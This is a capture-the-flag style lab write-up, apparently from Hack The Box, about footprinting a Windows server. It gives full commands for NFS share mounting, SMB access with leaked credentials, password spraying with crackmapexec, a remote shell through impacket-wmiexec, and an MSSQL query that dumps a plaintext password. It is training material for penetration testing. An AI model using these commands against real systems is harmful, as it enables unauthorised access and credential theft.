# Footprinting Lab — Medium: NFS, SMB & MSSQL Credential Hunting (Windows)

In this lab, I was tasked with footprinting Inlanefreight's second server, a Windows host accessible to everyone on the internal network. The objective was to enumerate the server and recover the credentials of a user named `HTB`, created by the client as proof of access. The lab hinted that SQL Server Management Studio could edit the last 200 entries of a database, and reminded me that every Windows system has an Administrator account.

I started by enumerating all TCP ports on the target:

```bash
sudo nmap -sV -sC -p- 10.129.181.167 --open
```

The scan revealed a Windows Server 2019 host (`WINMEDIUM`) with RPC, SMB, NFS (port 2049), RDP (3389), and WinRM (5985) — notably, no MSSQL port was visible.

## Step 1 — NFS: the exposed support tickets

I checked the NFS exports and found a share open to everyone:

```bash
showmount -e 10.129.181.167
# Export list for 10.129.181.167:
# /TechSupport (everyone)
sudo mkdir -p /mnt/nfs
sudo mount -t nfs 10.129.181.167:/TechSupport /mnt/nfs -o nolock
```

The share directory was owned by `nobody:nogroup` with `drwx------` permissions (the server squashes root), so I accessed it as the exact owner UID:

```bash
ls -ldn /mnt/nfs
# drwx------ 2 65534 65534 ... /mnt/nfs
sudo ls -la /mnt/nfs
```

Inside were hundreds of empty ticket files and exactly one with content (1305 bytes) — the file size gave it away:

```bash
sudo cat /mnt/nfs/ticket4238791283782.txt
```

The ticket was a support chat where the user `alex` pasted an SMTP config containing his credentials in plaintext: `alex:lol123!mD`.

## Step 2 — SMB: credentials in devshare

Alex's credentials worked on SMB but not for remote shells. Enumerating shares and the `devshare` folder:

```bash
smbclient -L //10.129.181.167/ -U 'alex%lol123!mD'
smbclient //10.129.181.167/devshare -U 'alex%lol123!mD'
```

Inside `devshare` there was an `important.txt` (16 bytes):

```text
smb: \> get important.txt
smb: \> exit
cat important.txt
# sa:87N1ns@slls83
```

This revealed the MSSQL `sa` credentials. ⚠️ **Watch out for the classic trap here:** the password is `87N1ns@slls83` — the second character after "87" is the digit **1**, not a lowercase "L". Misreading it as "Nl" made my later authentication attempts fail with `STATUS_LOGON_FAILURE` for a long time.

## Step 3 — Password reuse: the Administrator account

The `sa` login did not work on RDP or SMB directly, but per the hint about password reuse, I enumerated users and sprayed the password:

```bash
crackmapexec smb 10.129.181.167 -u 'alex' -p 'lol123!mD' --rid-brute
crackmapexec winrm 10.129.181.167 -u Administrator -p '87N1ns@slls83'
```

Result:

```
WINRM  10.129.181.167 5985  WINMEDIUM  [+] WINMEDIUM\Administrator:87N1ns@slls83 (Pwn3d!)
```

The Administrator account re-used the SQL password.

## Step 4 — MSSQL: reading the HTB user's password

With Administrator access, I connected to the Windows host and queried the MSSQL database. The SQL Server Browser (UDP 1434) was closed and no SQL port was exposed externally — the database only listens locally, which is why the hint referenced SQL Management Studio.

Via shell (or RDP + SSMS):

```bash
impacket-wmiexec 'Administrator:87N1ns@slls83'@10.129.181.167
```

```cmd
sqlcmd -S localhost -Q "SELECT * FROM accounts.dbo.devsacc WHERE name = 'HTB'"
```

(Equivalent GUI path in SSMS: Databases → accounts → Graph Tables → right-click `dbo.devsacc` → Select Top 1000 Rows → append `WHERE [name] like '%HTB%';`)

The query returned the row for user `HTB` with the password in plaintext, completing the lab:

```
lnch7ehrdn43i7AoqVPK4zWR
```

## Key takeaways

- NFS with `(everyone)` exports and no user authentication exposes internal files to the whole network; the `root_squash` mechanism can be navigated by matching the exported directory's owner UID.
- Support tickets and config files are prime credential-leak locations.
- A single mistyped character (`N1` vs `Nl`) can waste minutes of authentication attempts — transcribe credentials carefully.
- Password reuse between a SQL `sa` account and the Windows `Administrator` account turned a database credential into full system compromise (`Pwn3d!`).
- MSSQL listening only on localhost is invisible to network scans; once you have a local shell, `sqlcmd` reaches it directly.



<img width="1073" height="443" alt="image" src="https://github.com/user-attachments/assets/f77076c6-cd53-4e36-82ba-ed98b664316e" />
<img width="1002" height="662" alt="image" src="https://github.com/user-attachments/assets/6f7c35be-9ef4-403d-bd48-3b925ae81c32" />
<img width="840" height="722" alt="image" src="https://github.com/user-attachments/assets/e2604b60-0c57-44d2-8c58-3ff12b38519d" />
<img width="1013" height="577" alt="image" src="https://github.com/user-attachments/assets/063742a9-759f-47c8-b7e5-854e9965b817" />
<img width="981" height="485" alt="image" src="https://github.com/user-attachments/assets/5b5ba31c-7093-4911-9a77-d5d16fd4c458" />
<img width="1036" height="498" alt="image" src="https://github.com/user-attachments/assets/d4c6035c-445a-4dc2-a5e0-1168e3f709ec" />
<img width="1013" height="706" alt="image" src="https://github.com/user-attachments/assets/88c0f3e3-a95b-443a-ba42-08c5d79db975" />




